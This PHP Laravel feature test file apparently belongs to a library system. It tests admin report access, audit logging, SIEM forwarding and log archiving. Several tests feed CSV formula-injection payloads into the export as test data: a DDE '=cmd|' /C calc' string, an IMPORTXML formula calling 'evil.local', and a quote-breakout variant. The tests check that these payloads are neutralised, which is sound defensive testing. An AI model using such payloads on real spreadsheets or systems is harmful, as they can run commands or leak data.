<?php

namespace Tests\Feature\Admin;

use App\Enums\LoanStatus;
use App\Models\ActivityLog;
use App\Models\Book;
use App\Models\Loan;
use App\Models\User;
use App\Services\ActivityLogger;
use Database\Seeders\RoleSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;

class ReportAndAuditLogTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        $this->seed(RoleSeeder::class);
    }

    public function test_non_admin_cannot_access_reports_or_audit_logs(): void
    {
        $anggota = User::factory()->anggota()->create();
        $petugas = User::factory()->petugas()->create();

        $this->get(route('admin.reports.index'))->assertRedirect(route('login'));
        $this->get(route('admin.audit-logs.index'))->assertRedirect(route('login'));

        $this->actingAs($anggota)->get(route('admin.reports.index'))->assertForbidden();
        $this->actingAs($anggota)->get(route('admin.reports.export'))->assertForbidden();
        $this->actingAs($anggota)->get(route('admin.audit-logs.index'))->assertForbidden();

        $this->actingAs($petugas)->get(route('admin.reports.index'))->assertForbidden();
        $this->actingAs($petugas)->get(route('admin.reports.export'))->assertForbidden();
        $this->actingAs($petugas)->get(route('admin.audit-logs.index'))->assertForbidden();
    }

    public function test_admin_can_filter_loan_reports_by_date_and_status(): void
    {
        $admin = User::factory()->admin()->create();

        $bookOld = Book::factory()->create(['title' => 'Buku Bulan Lalu']);
        $bookRecent = Book::factory()->create(['title' => 'Buku Hari Ini']);

        Loan::factory()->returned()->create([
            'book_id' => $bookOld->id,
            'requested_at' => now()->subDays(20),
        ]);

        Loan::factory()->borrowed()->create([
            'book_id' => $bookRecent->id,
            'requested_at' => now(),
        ]);

        // Filter berdasarkan status borrowed
        $resStatus = $this->actingAs($admin)->get(route('admin.reports.index', [
            'status' => LoanStatus::Borrowed->value,
        ]));
        $resStatus->assertOk();
        $resStatus->assertSee('Buku Hari Ini');
        $resStatus->assertDontSee('Buku Bulan Lalu');

        // Filter berdasarkan rentang tanggal 5 hari terakhir
        $resDate = $this->actingAs($admin)->get(route('admin.reports.index', [
            'start_date' => now()->subDays(5)->toDateString(),
            'end_date' => now()->toDateString(),
        ]));
        $resDate->assertOk();
        $resDate->assertSee('Buku Hari Ini');
        $resDate->assertDontSee('Buku Bulan Lalu');
    }

    public function test_csv_export_neutralizes_formula_injection_and_excludes_sensitive_data(): void
    {
        $admin = User::factory()->admin()->create();
        $member = User::factory()->anggota()->create([
            'name' => '=cmd|\' /C calc\'!A0',
            'password' => 'SuperSecretPassword123!',
        ]);
        $book = Book::factory()->create([
            'title' => '+SUM(1,2) Buku Injeksi',
        ]);

        Loan::factory()->create([
            'member_id' => $member->id,
            'book_id' => $book->id,
            'status' => LoanStatus::Rejected,
            'rejection_reason' => '@IMPORTXML("http://evil.local")',
        ]);

        $response = $this->actingAs($admin)->get(route('admin.reports.export'));

        $response->assertOk();
        $csvContent = $response->streamedContent();

        $this->assertStringContainsString("'=cmd|' /C calc'!A0", $csvContent);
        $this->assertStringContainsString("'+SUM(1,2) Buku Injeksi", $csvContent);
        $this->assertStringContainsString("'@IMPORTXML", $csvContent);
        $this->assertStringNotContainsString($member->password, $csvContent);
    }

    public function test_admin_can_view_and_filter_audit_logs(): void
    {
        $admin = User::factory()->admin()->create();

        ActivityLogger::record(
            action: 'book.created',
            description: 'Menambahkan buku Algoritma Pemrograman',
            subject: null,
            actor: $admin,
        );

        ActivityLogger::record(
            action: 'user.status_changed',
            description: 'Mengubah status akun anggota',
            subject: null,
            actor: $admin,
        );

        $response = $this->actingAs($admin)->get(route('admin.audit-logs.index', [
            'action' => 'book.created',
        ]));

        $response->assertOk();
        $response->assertSee('Menambahkan buku Algoritma Pemrograman');
        $response->assertDontSee('Mengubah status akun anggota');
    }

    public function test_admin_can_view_and_filter_failed_login_audit_logs(): void
    {
        $admin = User::factory()->admin()->create();
        $petugas = User::factory()->petugas()->create();
        $anggota = User::factory()->anggota()->create();

        $this->from(route('login'))->post(route('login'), [
            'email' => 'intruder@example.com',
            'password' => 'InvalidPass123!',
        ]);

        ActivityLogger::record(
            action: 'book.created',
            description: 'Menambahkan buku Lainnya',
            subject: null,
            actor: $admin,
        );

        $resFilter = $this->actingAs($admin)->get(route('admin.audit-logs.index', [
            'action' => ActivityLog::ACTION_LOGIN_FAILED,
            'search' => 'intruder@example.com',
        ]));

        $resFilter->assertOk();
        $resFilter->assertSee(ActivityLog::ACTION_LOGIN_FAILED);
        $resFilter->assertSee('intruder@example.com');
        $resFilter->assertSee('Tamu');
        $resFilter->assertDontSee('Menambahkan buku Lainnya');

        $this->actingAs($petugas)->get(route('admin.audit-logs.index'))->assertForbidden();
        $this->actingAs($anggota)->get(route('admin.audit-logs.index'))->assertForbidden();
    }

    public function test_unauthorized_role_and_policy_access_are_recorded_in_audit_logs_and_forwarded_to_siem(): void
    {
        config([
            'library.audit.siem_enabled' => true,
            'library.audit.siem_channel' => 'audit_siem',
        ]);

        $petugas = User::factory()->petugas()->create();
        $anggota = User::factory()->anggota()->create();

        // Akses lintas role (RoleMiddleware -> 403) wajib tercatat
        $this->actingAs($petugas)->get(route('admin.audit-logs.index'))->assertForbidden();
        $this->assertDatabaseHas('activity_logs', [
            'user_id' => $petugas->id,
            'action' => ActivityLog::ACTION_ACCESS_DENIED,
        ]);

        // Akses lintas kepemilikan (disamarkan 404 anti-ID enumeration) tetap wajib tercatat ke audit log
        $otherMember = User::factory()->anggota()->create();
        $otherLoan = Loan::factory()->create(['member_id' => $otherMember->id]);
        $this->actingAs($anggota)->get(route('member.loans.show', $otherLoan))->assertNotFound();

        $this->assertSame(
            2,
            ActivityLog::query()->where('action', ActivityLog::ACTION_ACCESS_DENIED)->count()
        );

        // Pastikan file SIEM JSON tertulis untuk hari ini
        $siemFile = storage_path('logs/audit-siem-'.now()->format('Y-m-d').'.log');
        $this->assertFileExists($siemFile);
        $siemContent = (string) file_get_contents($siemFile);
        $this->assertStringContainsString(ActivityLog::ACTION_ACCESS_DENIED, $siemContent);
    }

    public function test_audit_archive_command_archives_logs_older_than_hot_retention_and_purges_safely(): void
    {
        Storage::fake('audit_archive');
        config([
            'library.backup.archive_password' => 'AuditColdKey123!',
            'library.audit.archive_disk' => 'audit_archive',
            'library.audit.archive_directory' => 'audit-logs',
            'library.audit.hot_retention_days' => 90,
        ]);

        $admin = User::factory()->admin()->create();

        $oldLog = ActivityLogger::record(
            action: 'book.created',
            description: 'Log lama 120 hari lalu',
            actor: $admin,
        );
        $oldLog->forceFill(['created_at' => now()->subDays(120)])->save();

        $recentLog = ActivityLogger::record(
            action: 'book.updated',
            description: 'Log baru 10 hari lalu',
            actor: $admin,
        );
        $recentLog->forceFill(['created_at' => now()->subDays(10)])->save();

        // Uji mode --no-purge dulu
        $this->artisan('app:audit-archive', ['--no-purge' => true])->assertExitCode(0);
        $this->assertDatabaseHas('activity_logs', ['id' => $oldLog->id]);

        // Jalankan dengan purge normal -> hanya log > 90 hari yang dipindahkan ke Cold dan dihapus dari Hot
        $this->artisan('app:audit-archive')->assertExitCode(0);

        $this->assertDatabaseMissing('activity_logs', ['id' => $oldLog->id]);
        $this->assertDatabaseHas('activity_logs', ['id' => $recentLog->id]);
        $this->assertDatabaseHas('activity_logs', ['action' => 'audit.archived']);

        $archiveFiles = Storage::disk('audit_archive')->files('audit-logs');
        $zipFiles = array_values(array_filter($archiveFiles, static fn (string $f): bool => str_ends_with($f, '.zip')));
        $this->assertCount(2, $zipFiles);
        Storage::disk('audit_archive')->assertExists($zipFiles[0].'.sha256');
    }

    public function test_csv_export_prevents_backslash_quote_breakout_formula_injection(): void
    {
        $admin = User::factory()->admin()->create();
        $member = User::factory()->anggota()->create([
            'name' => 'Budi\\",=SUM(1,1),\\"',
        ]);
        Loan::factory()->create([
            'member_id' => $member->id,
            'status' => LoanStatus::Rejected,
            'rejected_by' => $admin->id,
            'rejected_at' => now(),
            'rejection_reason' => 'Ditolak\\",+cmd|\' /C calc\'!A0,\\"',
        ]);

        $response = $this->actingAs($admin)->get(route('admin.reports.export'));
        $response->assertOk();

        $csv = $response->streamedContent();
        $lines = array_values(array_filter(
            preg_split("/\r\n|\n|\r/", trim($csv)) ?: [],
            static fn (string $line): bool => $line !== ''
        ));

        $this->assertCount(2, $lines);
        $parsedRow = str_getcsv($lines[1], ',', '"', '');
        $this->assertCount(16, $parsedRow);
        $this->assertSame('Budi\\",=SUM(1,1),\\"', $parsedRow[1]);
        $this->assertSame('Ditolak\\",+cmd|\' /C calc\'!A0,\\"', $parsedRow[15]);
    }
}
